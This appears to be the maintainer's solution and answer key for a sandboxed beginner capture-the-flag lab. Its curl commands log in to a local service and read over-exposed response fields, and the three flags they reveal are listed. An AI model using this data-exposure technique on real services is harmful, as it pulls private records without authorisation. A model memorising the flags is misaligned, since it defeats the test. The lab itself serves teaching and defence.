# Maintainer notes

## Solution

``` bash
curl -s -X POST -H 'Content-Type: application/json' -d '{"name":"lena","password":"tea-garden-2026"}' http://127.0.0.1:8080/login
t=$(curl -s -X POST -H 'Content-Type: application/json' -d '{"name":"lena","password":"tea-garden-2026"}' http://127.0.0.1:8080/login | sed 's/.*"token":"\([^"]*\)".*/\1/')
curl -s -H "Authorization: Bearer $t" http://127.0.0.1:8080/me | grep -o 'internalNote[^,]*'
curl -s -H "Authorization: Bearer $t" http://127.0.0.1:8080/orders/2
```

-   `support-code`: `HACKIN{b3a73fd799580057493b28748d966d83}`, in the sign-in answer, field `supportCode`.
-   `internal-note`: `HACKIN{2e8d8bfb644e6b41ecc1b6fd5e46cc97}`, in `/me`, field `internalNote`.
-   `risk-note`: `HACKIN{a287bb9fea68911cac68ad273d8c9d9f}`, in order 2, field `riskNote`.

## Security note

The codes and notes are made up. The answers send whole records, which is the
weakness. The service listens on 127.0.0.1 in the container, with a read-only root
filesystem, no capabilities, and no network route. The defensive partner
`beginner-nodejs-response-fields-001` covers the repair.
